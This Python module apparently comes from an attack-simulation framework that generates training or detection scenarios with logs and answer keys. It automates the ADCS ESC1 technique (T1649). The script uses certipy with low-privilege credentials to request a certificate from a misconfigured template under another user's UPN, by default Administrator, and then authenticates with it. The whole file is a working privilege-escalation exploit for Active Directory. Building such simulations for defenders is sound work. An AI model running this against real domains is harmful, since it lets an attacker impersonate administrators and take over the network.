#!/usr/bin/env python3
# attack-sim/atomic-attacks/adcs_esc1.py
"""
ADCS ESC1 Exploitation - T1649

Exploit misconfigured certificate template to obtain certificate as another user.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1649"
TECHNIQUE_NAME = "ADCS ESC1 Exploitation"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    template_name: str = "VulnerableTemplate",
    target_user: str = "Administrator",
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute ADCS ESC1 attack."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Request certificate with attacker-specified UPN
    args = [
        "req",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-ca", f"{domain.netbios}-CA",
        "-template", template_name,
        "-upn", f"{target_user}@{domain.name}",
        "-out", f"/tmp/esc1_{target_user}.pfx",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=f"{TECHNIQUE_NAME} - Request",
        tool="certipy",
        args=args,
    )

    if not result.success:
        return False

    # Authenticate with the certificate
    auth_args = [
        "auth",
        "-pfx", f"/tmp/esc1_{target_user}.pfx",
        "-dc-ip", domain.dc_ip,
    ]

    auth_result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=f"{TECHNIQUE_NAME} - Authenticate",
        tool="certipy",
        args=auth_args,
    )

    if auth_result.success:
        output_callback(f"\n[+] ESC1 exploitation complete!")
        output_callback(f"    Now authenticated as: {target_user}@{domain.name}")

    return auth_result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--template", "-t", default="VulnerableTemplate")
    parser.add_argument("--target-user", "-u", default="Administrator")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.template, args.target_user, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
